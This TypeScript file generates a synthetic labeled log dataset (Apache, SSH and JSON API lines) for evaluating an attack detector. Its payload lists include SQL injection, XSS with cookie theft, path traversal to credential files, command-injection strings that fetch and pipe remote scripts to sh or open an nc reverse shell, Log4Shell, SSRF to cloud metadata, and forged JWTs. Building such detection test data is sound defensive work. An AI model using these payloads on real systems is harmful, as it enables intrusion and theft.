// Synthetic labeled ground truth for evaluation. Different seed and payload variants than generate-samples.ts.
import type { AttackCategory } from '../src/lib/detection/types';
import { apacheLine, benignUa, benignWebRequest, BROWSER_UAS, ipv4, makeRng, sshLine, type Rng } from './loggen';

export interface Label { isAttack: boolean; category: AttackCategory }
export interface EvalDataset { text: string; labels: Label[]; formats: string[]; referenceYear: number }

const START = Date.UTC(2024, 4, 14, 0, 0, 0);
const DAY = 86_400_000;
const BENIGN: Label = { isAttack: false, category: 'Benign' };

type Row = { t: number; line: string; label: Label };

// Payload variants: encoded, mixed-case, alternate syntax. Some are deliberately hard for signature rules.
const SQLI = [
  '/products?id=1%27%20UnIoN%20SeLeCt%20NULL,NULL,version()--%20-',
  '/news?id=-1/**/UNION/**/ALL/**/SELECT/**/1,2,3',
  "/user?name=x%27%29%20OR%20%28%271%27%3D%271",
  '/item?id=5%20AND%20(SELECT%20*%20FROM%20(SELECT(SLEEP(5)))a)',
  '/item?id=1%20AND%20EXTRACTVALUE(1,CONCAT(0x7e,(SELECT%20user())))',
  '/login?u=admin%27%23',
  "/search?q=1%27%3B%20WAITFOR%20DELAY%20%270%3A0%3A5%27--",
  '/p?id=1%20ORDER%20BY%2010--',
  '/p?id=1%20and%201=2',
  '/p?cat=1%27%20having%201=1--',
  '/p?id=1%27%20oR%20%27a%27%3D%27a',
  '/p?id=1%3BSELECT%20pg_sleep(5)',
  '/p?id=0x31%20or%20true',
  '/api/v1/items?id=1%20UNION%0ASELECT%20password%20FROM%20users',
];
const XSS = [
  '/search?q=%3CScRiPt%3Ealert(document.domain)%3C/ScRiPt%3E',
  '/search?q=%22%3E%3Cimg%20src%3Dx%20onerror%3Dprompt(1)%3E',
  '/view?x=%3Csvg%2Fonload%3Dconfirm(1)%3E',
  '/view?x=%3Cbody%20onload%3Dalert(1)%3E',
  "/go?u=javascript:eval(atob('YWxlcnQoMSk='))",
  '/search?q=%253Cscript%253Ealert(1)%253C%252Fscript%253E',
  '/view?x=<details open ontoggle=alert(1)>',
  '/view?x=<iframe src="javascript:alert(1)">',
  '/view?x=%3Ca%20href%3D%22jav%26%23x09%3Bascript%3Aalert(1)%22%3Ex%3C/a%3E',
  '/view?name=%3Cimg%20src%3D1%20href%3D1%20onerror%3D%22javascript%3Adocument.location%3D%27http%3A//x.example/%3F%27%2Bdocument.cookie%22%3E',
  '/view?x=%3CScr%00ipt%3Ealert(1)%3C/script%3E',
];
const TRAVERSAL = [
  '/static/..%2f..%2f..%2fetc%2fshadow',
  '/download?f=....//....//....//etc/passwd',
  '/img?p=%252e%252e%252f%252e%252e%252fetc%252fhosts',
  '/read?f=..%5c..%5c..%5cwindows%5cwin.ini',
  '/file?name=/etc/passwd%00.jpg',
  '/f?x=php://filter/convert.base64-encode/resource=index.php',
  '/x/..;/..;/admin',
  '/f?p=%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd',
  '/f?p=%2e%2e/%2e%2e/boot.ini',
];
const CMDI = [
  '/ping?ip=127.0.0.1%3Bcat%20/etc/passwd',
  '/ping?ip=8.8.8.8%7Cwhoami',
  '/run?c=$(curl%20http://203.0.113.9/x%7Csh)',
  '/ping?h=x%26%26id',
  '/ping?h=%60uname%20-a%60',
  '/ping?h=a%0Aid',
  '/ping?h=1.1.1.1%20%26%20ping%20-c%2010%20127.0.0.1',
  '/ping?h=;%24IFS%249id',
  '/?q=${jndi:ldap://x.example/a}',
  '/ping?h=x%7C%7Cnc%20-e%20/bin/sh%2010.1.1.1%209001',
];
const PROBES = ['/.env', '/.git/config', '/wp-login.php', '/wp-admin/', '/admin', '/phpmyadmin/', '/.aws/credentials', '/backup.sql', '/server-status', '/config.php', '/xmlrpc.php', '/actuator/env', '/.htaccess', '/cgi-bin/test'];
const SCANNER_UAS = ['Nikto/2.5.0', 'sqlmap/1.8#stable (https://sqlmap.org)', 'Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)', 'gobuster/3.6', 'Mozilla/5.0 zgrab/0.x', 'WPScan v3.8.25 (https://wpscan.com/)', 'masscan/1.3 (https://github.com/robertdavidgraham/masscan)'];

// Benign high-entropy hard negatives (OAuth callbacks, JWTs, UUIDs, hashed assets) plus attacks hidden inside such parameters.
// Uses its own seeded RNG so the rest of the dataset is byte-for-byte unchanged.
const B64 = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_';
const HEX = '0123456789abcdef';
const rnd = (r: Rng, n: number, alphabet = B64) => Array.from({ length: n }, () => alphabet[r.int(0, alphabet.length - 1)]).join('');
const uuid = (r: Rng) => [8, 4, 4, 4, 12].map((n) => rnd(r, n, HEX)).join('-');
const jwt = (r: Rng) => `eyJ${rnd(r, r.int(30, 40))}.${rnd(r, r.int(60, 120))}.${rnd(r, 43)}`;
const HIDDEN: { payload: string; category: AttackCategory }[] = [
  { payload: '%27%20OR%20%271%27%3D%271%27--', category: 'SQL Injection' },
  { payload: '1%27%20UNION%20ALL%20SELECT%20username,password%20FROM%20accounts--', category: 'SQL Injection' },
  { payload: '%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E', category: 'Cross-Site Scripting' },
  { payload: '%22%3E%3Csvg%20onload%3Dalert(document.domain)%3E', category: 'Cross-Site Scripting' },
  { payload: '..%2f..%2f..%2f..%2fetc%2fpasswd', category: 'Path Traversal' },
  { payload: '%2e%2e%5c%2e%2e%5cwindows%5cwin.ini', category: 'Path Traversal' },
  { payload: '%3Bcat%20/etc/shadow', category: 'Command Injection' },
  { payload: '$(wget%20http://198.51.100.9/s.sh%7Csh)', category: 'Command Injection' },
];
const PARAMS = ['state', 'token', 'nonce', 'sid', 'id_token', 'session_state'];

function highEntropyRows(): Row[] {
  const r = makeRng(31337);
  const rows: Row[] = [];
  const mk = (ip: string, path: string, status: number, label: Label) => {
    const t = START + r.int(0, DAY);
    rows.push({ t, line: apacheLine({ ip, t, method: 'GET', path, status, ua: r.pick(BROWSER_UAS), ref: '-', bytes: r.int(100, 9000) }), label });
  };
  const users = Array.from({ length: 30 }, () => ipv4(r));
  const user = () => r.pick(users);
  for (let i = 0; i < 55; i++) mk(user(), `/auth/callback?code=${rnd(r, r.int(40, 90))}&state=${rnd(r, r.int(24, 48))}`, r.pick([200, 302]), BENIGN);
  for (let i = 0; i < 40; i++) mk(user(), `/${r.pick(['api/session', 'api/me', 'verify', 'sso/landing'])}?${r.pick(['token', 'access_token', 'id_token'])}=${jwt(r)}`, r.pick([200, 200, 302]), BENIGN);
  for (let i = 0; i < 40; i++) mk(user(), r.pick([`/api/orders/${uuid(r)}`, `/api/users/${uuid(r)}/profile`, `/files/${uuid(r)}/download`, `/api/v2/items/${uuid(r)}?expand=1`]), 200, BENIGN);
  for (let i = 0; i < 45; i++) {
    const h = rnd(r, r.int(8, 12), HEX);
    mk(user(), r.pick([`/_next/static/chunks/${rnd(r, 6, 'abcdefghijklmnop')}-${h}.js`, `/assets/app.${h}.css`, `/fonts/inter-var.${h}.woff2`, `/static/img/logo-${h}.svg`, `/app.js?v=${h}`, `/_next/static/${rnd(r, 21)}/_buildManifest.js`]), r.pick([200, 200, 304]), BENIGN);
  }
  const attackers = Array.from({ length: 4 }, () => ipv4(r));
  for (let i = 0; i < 32; i++) {
    const h = r.pick(HIDDEN);
    const lead = r.chance(0.5) ? `code=${rnd(r, r.int(30, 60))}&` : '';
    mk(r.pick(attackers), `/auth/callback?${lead}${r.pick(PARAMS)}=${h.payload}`, r.pick([200, 302, 400, 403, 500]), { isAttack: true, category: h.category });
  }
  return rows;
}

function webRows(r: Rng): Row[] {
  const rows: Row[] = [];
  const mk = (ip: string, t: number, path: string, status: number, ua: string, label: Label, method = 'GET', ref = '-') =>
    rows.push({ t, line: apacheLine({ ip, t, method, path, status, ua, ref, bytes: r.int(100, 9000) }), label });

  // benign population: 70 IPs with a skewed popularity
  const users = Array.from({ length: 70 }, () => ({ ip: ipv4(r), w: r.next() ** 2 }));
  const totalW = users.reduce((s, u) => s + u.w, 0);
  const pickUser = () => {
    let x = r.next() * totalW;
    for (const u of users) if ((x -= u.w) <= 0) return u.ip;
    return users[0].ip;
  };
  for (let i = 0; i < 1250; i++) {
    const t = START + r.int(0, DAY);
    const req = benignWebRequest(r);
    mk(pickUser(), t, req.path, req.status, benignUa(r, req.path), BENIGN, req.method, req.ref);
  }
  // hard benign negatives: a legitimate crawler hammering many pages, and a broken-link checker with many 404s
  const crawler = ipv4(r);
  const ct = START + r.int(0, DAY - 600_000);
  for (let i = 0; i < 140; i++) mk(crawler, ct + i * 800, `/products/item-${r.int(1, 400)}`, 200, 'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)', BENIGN);
  const checker = ipv4(r);
  const kt = START + r.int(0, DAY - 600_000);
  for (let i = 0; i < 30; i++) mk(checker, kt + i * 5000, `/blog/post-${i}`, r.chance(0.35) ? 404 : 200, 'LinkChecker/9.4', BENIGN);
  for (const q of ['O%27Brien+%26+Sons', 'select+committee+report', 'UNION+station+schedule', 'how+to+drop+a+class', 'script+writing+jobs', "d'Artagnan+book", 'javascript%3A+a+primer', 'insert+into+a+sentence', 'update+tracker', 'sleep+tracker+app', 'admin+assistant+jobs', 'alert+dialog+design', 'cat+%2Fetc+style+guides'])
    for (let k = 0; k < 3; k++) mk(pickUser(), START + r.int(0, DAY), `/search?q=${q}`, 200, r.pick(BROWSER_UAS), BENIGN);
  for (let k = 0; k < 12; k++) mk(pickUser(), START + r.int(0, DAY), '/admin/login', r.pick([200, 302]), r.pick(BROWSER_UAS), BENIGN); // staff using the real admin panel

  // attacks
  const attackers = Array.from({ length: 14 }, () => ipv4(r));
  const generic = r.pick(BROWSER_UAS);
  const inject = (list: string[], n: number, cat: AttackCategory) => {
    for (let i = 0; i < n; i++) mk(r.pick(attackers), START + r.int(0, DAY), r.pick(list), r.pick([200, 200, 400, 403, 404, 500]), r.chance(0.7) ? generic : r.pick(BROWSER_UAS), { isAttack: true, category: cat });
  };
  inject(SQLI, 120, 'SQL Injection');
  inject(XSS, 90, 'Cross-Site Scripting');
  inject(TRAVERSAL, 70, 'Path Traversal');
  inject(CMDI, 70, 'Command Injection');
  const SCAN: Label = { isAttack: true, category: 'Vulnerability Scanner' };
  for (let b = 0; b < 8; b++) {
    // tool-UA scanners
    const ip = ipv4(r), ua = r.pick(SCANNER_UAS), t0 = START + r.int(0, DAY - 60_000);
    for (let i = 0; i < r.int(8, 25); i++) mk(ip, t0 + i * 400, r.pick(PROBES), 404, ua, SCAN);
  }
  for (let b = 0; b < 8; b++) {
    // scanners hiding behind a browser UA: probe burst plus junk paths
    const ip = ipv4(r), ua = r.pick(BROWSER_UAS), t0 = START + r.int(0, DAY - 60_000);
    for (let i = 0; i < r.int(6, 20); i++) mk(ip, t0 + i * 700, r.chance(0.8) ? r.pick(PROBES) : `/${r.int(100000, 999999).toString(36)}.php`, r.pick([404, 404, 403]), ua, SCAN);
  }
  for (let b = 0; b < 6; b++) {
    // slow and low: 3 probes spread over hours, hard for any per-IP rule
    const ip = ipv4(r);
    for (let i = 0; i < 3; i++) mk(ip, START + r.int(0, DAY), r.pick(PROBES), 404, r.pick(BROWSER_UAS), SCAN);
  }
  rows.push(...highEntropyRows());
  return rows;
}

function sshRows(r: Rng): Row[] {
  const rows: Row[] = [];
  const add = (t: number, msg: string, label: Label) => rows.push({ t, line: sshLine(t, msg, r.int(1000, 40000)), label });
  const ATK = (category: AttackCategory): Label => ({ isAttack: true, category });
  const users = ['alice', 'bob', 'carol', 'deploy', 'ubuntu', 'dev'];
  const staff = Array.from({ length: 12 }, () => ({ u: r.pick(users), ip: `192.168.${r.int(0, 4)}.${r.int(2, 200)}` }));
  for (let i = 0; i < 280; i++) {
    const t = START + r.int(0, DAY);
    const { u, ip } = r.pick(staff);
    const port = r.int(30000, 60000);
    for (let k = r.chance(0.18) ? r.int(1, 3) : 0; k > 0; k--) add(t - k * 12_000, `Failed password for ${u} from ${ip} port ${port} ssh2`, BENIGN);
    add(t, `Accepted ${r.pick(['publickey', 'password'])} for ${u} from ${ip} port ${port} ssh2`, BENIGN);
    add(t + r.int(30_000, 900_000), `Disconnected from user ${u} ${ip} port ${port}`, BENIGN);
  }
  // hard negative: a forgetful admin failing 4 times over 40 minutes before succeeding
  const t0 = START + r.int(0, DAY - 3_000_000);
  for (let k = 0; k < 4; k++) add(t0 + k * 600_000, 'Failed password for deploy from 192.168.9.9 port 41000 ssh2', BENIGN);
  add(t0 + 2_500_000, 'Accepted password for deploy from 192.168.9.9 port 41000 ssh2', BENIGN);

  // brute force
  for (let b = 0; b < 10; b++) {
    const ip = ipv4(r), user = r.pick(['root', 'admin', 'ubuntu']);
    let t = START + r.int(0, DAY - 600_000);
    const n = r.int(10, 60);
    for (let i = 0; i < n; i++, t += r.int(1000, 5000)) {
      const port = r.int(30000, 60000);
      if (user === 'admin' && r.chance(0.5)) add(t, `Invalid user admin from ${ip} port ${port}`, ATK('Brute Force'));
      add(t, `Failed password for ${user === 'admin' ? 'invalid user ' : ''}${user} from ${ip} port ${port} ssh2`, ATK('Brute Force'));
    }
    if (b < 2) add(t + 3000, `Accepted password for ${user} from ${ip} port ${r.int(30000, 60000)} ssh2`, ATK('Brute Force')); // successful compromise
  }
  // credential stuffing
  const names = ['test', 'oracle', 'postgres', 'git', 'ftpuser', 'guest', 'pi', 'jenkins', 'www-data', 'mysql', 'tomcat', 'support'];
  for (let b = 0; b < 6; b++) {
    const ip = ipv4(r);
    let t = START + r.int(0, DAY - 600_000);
    for (let i = 0, n = r.int(8, 40); i < n; i++, t += r.int(2000, 8000)) add(t, `Failed password for invalid user ${r.pick(names)} from ${ip} port ${r.int(30000, 60000)} ssh2`, ATK('Credential Stuffing'));
  }
  // slow and low: 4-6 attempts spread over hours; a per-IP threshold rule cannot see these
  for (let b = 0; b < 3; b++) {
    const ip = ipv4(r);
    for (let i = 0, n = r.int(4, 6); i < n; i++) add(START + r.int(0, DAY), `Failed password for root from ${ip} port ${r.int(30000, 60000)} ssh2`, ATK('Brute Force'));
  }
  return rows;
}

// JSON-lines block (Vercel/Pino/CloudWatch-style API logs). Own seed, appended after the other blocks so they stay byte-for-byte unchanged.
const b64u = (o: unknown) => Buffer.from(JSON.stringify(o)).toString('base64url');
const jwtWith = (r: Rng, header: object, signed = true) => `${b64u(header)}.${b64u({ sub: `u${r.int(1, 999)}`, iat: 1715644800 })}.${signed ? rnd(r, 43) : ''}`;

function jsonRows(): Row[] {
  const r = makeRng(7777);
  const rows: Row[] = [];
  const UA = r.pick(BROWSER_UAS);
  const ATK = (category: AttackCategory): Label => ({ isAttack: true, category });
  const emit = (ip: string, t: number, method: string, path: string, status: number, label: Label, o: { auth?: string; user?: string; msg?: string } = {}) => {
    const style = r.int(0, 2);
    const msg = o.msg ?? 'request completed';
    const body =
      style === 0
        ? { timestamp: t, method, path, statusCode: status, clientIp: ip, userAgent: UA, ...(o.auth ? { authorization: o.auth } : {}), ...(o.user ? { user: o.user } : {}), msg }
        : style === 1
          ? { level: status >= 500 ? 50 : status >= 400 ? 40 : 30, time: t, req: { method, url: path, headers: { 'user-agent': UA, ...(o.auth ? { authorization: o.auth } : {}) }, remoteAddress: ip }, res: { statusCode: status }, ...(o.user ? { user: o.user } : {}), msg }
          : { '@timestamp': new Date(t).toISOString(), '@message': JSON.stringify({ ip, method, path, status, userAgent: UA, ...(o.auth ? { authorization: o.auth } : {}), ...(o.user ? { user: o.user } : {}), msg }) };
    rows.push({ t, line: JSON.stringify(body), label });
  };
  const at = () => START + r.int(0, DAY);
  const users = Array.from({ length: 25 }, () => ipv4(r));
  const user = () => r.pick(users);
  const bearer = () => `Bearer ${jwtWith(r, r.pick([{ alg: 'HS256', typ: 'JWT' }, { alg: 'RS256', typ: 'JWT', kid: `key-${r.int(1, 9)}` }]))}`;

  // benign
  for (let i = 0; i < 90; i++) emit(user(), at(), 'GET', `/api/items?id=${r.int(1, 900)}&sort=${r.pick(['name', 'price', 'date'])}`, 200, BENIGN);
  for (let i = 0; i < 40; i++) emit(user(), at(), 'GET', `/auth/callback?code=${rnd(r, r.int(40, 80))}&state=${rnd(r, 32)}`, r.pick([200, 302]), BENIGN);
  for (let i = 0; i < 60; i++) emit(user(), at(), 'GET', r.pick(['/api/me', '/api/orders', '/api/profile']), 200, BENIGN, { auth: bearer() });
  for (let i = 0; i < 40; i++) emit(user(), at(), 'GET', `/api/orders/${uuid(r)}`, 200, BENIGN);
  for (let i = 0; i < 40; i++) {
    const h = rnd(r, 10, HEX);
    emit(user(), at(), 'GET', r.pick([`/_next/static/chunks/main-${h}.js`, `/assets/app.${h}.css`, `/fonts/inter.${h}.woff2`]), 200, BENIGN);
  }
  for (let i = 0; i < 20; i++) emit(user(), at(), 'GET', r.pick(['/login?redirect=/home', '/logout?next=/dashboard', '/checkout?return=/cart']), r.pick([200, 302]), BENIGN);
  for (let i = 0; i < 20; i++) emit(user(), at(), 'GET', `/api/image?url=${r.pick(['https://cdn.example.com/x.png', 'https://images.example.org/a/b.jpg'])}`, 200, BENIGN);
  for (let i = 0; i < 20; i++) emit(user(), at(), 'GET', r.pick(['/api/search?q=select+a+seat', '/api/search?q=union+station', '/api/search?q=drop+shipping']), 200, BENIGN);
  for (let i = 0; i < 25; i++) emit(user(), at(), 'GET', '/healthz', 200, BENIGN, { msg: r.pick(['health check ok', 'request completed']) });
  // hard negatives: one user mistyping a password a few times, then succeeding
  for (let i = 0; i < 8; i++) {
    const ip = user(), name = `user${i}`, t0 = at();
    for (let k = 0; k < r.int(1, 3); k++) emit(ip, t0 + k * 20_000, 'POST', '/api/auth/login', 401, BENIGN, { user: name, msg: 'invalid password' });
    emit(ip, t0 + 90_000, 'POST', '/api/auth/login', 200, BENIGN, { user: name });
  }
  for (let i = 0; i < 25; i++) emit(user(), at(), 'POST', '/api/comments', 201, BENIGN, { msg: r.pick(['comment created', 'select statement cached', 'order by date applied']) });

  // SSRF (the last two entries are DNS-based and invisible to signature rules)
  const ssrfIps = Array.from({ length: 4 }, () => ipv4(r));
  const SSRF = [
    '/api/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/',
    '/api/fetch?url=http%3A%2F%2F169.254.169.254%2Flatest%2Fuser-data',
    '/api/proxy?target=http://localhost:8080/admin',
    '/api/image?url=http://127.0.0.1:6379/',
    '/api/webhook?callback=http://[::1]:9000/',
    '/api/fetch?url=http://metadata.google.internal/computeMetadata/v1/instance/',
    '/api/fetch?url=gopher://127.0.0.1:6379/_FLUSHALL',
    '/api/fetch?uri=dict://127.0.0.1:11211/stats',
    '/api/proxy?dest=http://2130706433/',
    '/api/proxy?dest=http://0x7f000001/admin',
    '/api/feed?feed=http://192.168.0.1/router',
    '/api/fetch?url=http://10.0.0.5:8500/v1/kv/?recurse',
    '/api/fetch?url=http://172.17.0.1:2375/containers/json',
    '/api/fetch?url=file:///app/.env',
    '/api/fetch?url=http://user@127.0.0.1:80/',
    '/api/fetch?url=http://localtest.me/admin',
    '/api/fetch?url=http://attacker-rebind.example.net/latest/meta-data/',
  ];
  for (let i = 0; i < 50; i++) emit(r.pick(ssrfIps), at(), 'GET', r.pick(SSRF), r.pick([200, 200, 400, 403, 500]), ATK('SSRF'));

  // JWT abuse (the last group is a forged token with a normal-looking header: not detectable from the header alone)
  const jwtIps = Array.from({ length: 4 }, () => ipv4(r));
  for (let i = 0; i < 30; i++) emit(r.pick(jwtIps), at(), 'GET', '/api/me', 200, ATK('JWT Abuse'), { auth: `Bearer ${jwtWith(r, { alg: r.pick(['none', 'None', 'NONE']), typ: 'JWT' }, false)}` });
  for (let i = 0; i < 10; i++) emit(r.pick(jwtIps), at(), 'GET', '/api/me', 200, ATK('JWT Abuse'), { auth: `Bearer ${jwtWith(r, { alg: 'HS256', kid: r.pick(['../../../dev/null', "x' UNION SELECT 'k'--", '../../etc/passwd']) })}` });
  for (let i = 0; i < 6; i++) emit(r.pick(jwtIps), at(), 'GET', '/api/me', 200, ATK('JWT Abuse'), { auth: `Bearer ${jwtWith(r, { alg: 'HS256', typ: 'JWT' })}` });
  for (let b = 0; b < 4; b++) {
    const ip = ipv4(r), t0 = at();
    for (let i = 0; i < r.int(6, 12); i++) emit(ip, t0 + i * 4000, 'GET', '/api/me', 401, ATK('JWT Abuse'), { msg: r.pick(['invalid signature', 'jwt malformed', 'jwt expired']) });
  }

  // credential stuffing and brute force over JSON
  const names = ['admin', 'root', 'test', 'guest', 'support', 'dev', 'oracle', 'demo', 'info', 'sales'];
  for (let b = 0; b < 6; b++) {
    const ip = ipv4(r);
    let t = at();
    for (let i = 0, n = r.int(6, 14); i < n; i++, t += r.int(1000, 5000)) emit(ip, t, 'POST', '/api/auth/login', 401, ATK('Credential Stuffing'), { user: r.pick(names) });
  }
  for (let b = 0; b < 3; b++) {
    const ip = ipv4(r);
    let t = at();
    for (let i = 0, n = r.int(7, 15); i < n; i++, t += r.int(1000, 4000)) emit(ip, t, 'POST', '/api/session', 200, ATK('Brute Force'), { user: 'admin', msg: 'invalid password' });
  }

  // injection in JSON paths
  const injIp = Array.from({ length: 4 }, () => ipv4(r));
  const SQLI_J = ["/api/items?id=1' OR '1'='1", '/api/items?id=1%20UNION%20SELECT%20username,password%20FROM%20users--', "/api/search?q=' AND SLEEP(5)--", '/api/items?id=1;DROP%20TABLE%20users', '/api/items?id=1%20AND%201=1%20UNION%20ALL%20SELECT%20NULL,table_name%20FROM%20information_schema.tables'];
  const XSS_J = ['/api/search?q=<script>alert(1)</script>', '/api/comment?text=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E', '/api/profile?name=<svg onload=alert(1)>', '/api/go?u=javascript:alert(document.cookie)'];
  for (let i = 0; i < 40; i++) emit(r.pick(injIp), at(), 'GET', r.pick(SQLI_J), r.pick([200, 400, 500]), ATK('SQL Injection'));
  for (let i = 0; i < 30; i++) emit(r.pick(injIp), at(), 'GET', r.pick(XSS_J), r.pick([200, 400]), ATK('Cross-Site Scripting'));
  return rows;
}

export function generateEvalDataset(): EvalDataset {
  const r = makeRng(90210);
  const sorted = (rows: Row[]) => rows.sort((a, b) => a.t - b.t);
  const rows = [...sorted(webRows(r)), ...sorted(sshRows(r)), ...sorted(jsonRows())];
  return { text: rows.map((x) => x.line).join('\n') + '\n', labels: rows.map((x) => x.label), formats: ['apache', 'ssh', 'json'], referenceYear: 2024 };
}
